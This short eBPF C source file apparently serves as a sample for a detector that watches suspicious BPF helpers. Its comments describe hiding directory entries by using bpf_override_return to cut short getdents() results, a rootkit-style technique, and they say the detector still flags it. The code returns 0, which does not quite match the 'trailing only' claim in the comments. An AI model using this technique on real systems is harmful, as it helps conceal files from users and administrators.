// getdents_truncate.bpf.c — the only buffer-free way to drop directory entries.
//
// Technique: don't touch the buffer at all; use bpf_override_return (ID 58) to
// shorten the getdents() return count so the walker stops early. This avoids
// bpf_probe_write_user, but:
//   (a) bpf_override_return is itself a watched helper, so the detector still
//       catches it (just on a different query), and
//   (b) it can only drop entries from the END of the listing — you cannot hide a
//       specific entry in the middle, so it is not a general directory-hide.
//
// Static helper-set demo; classic-style helper decls; kprobe/ section.

static long (*bpf_override_return)(void *ctx, unsigned long rc) = (void *)58;
static unsigned long long (*bpf_get_current_pid_tgid)(void) = (void *)14;

__attribute__((section("kprobe/hide_dirent_truncate"), used))
int hide_dirent_truncate(void *ctx)
{
    unsigned long long pid = bpf_get_current_pid_tgid();
    bpf_override_return(ctx, 0);   // <-- helper 58; shortens the listing (trailing only)
    return (int)pid;
}

char _license[] __attribute__((section("license"), used)) = "GPL";
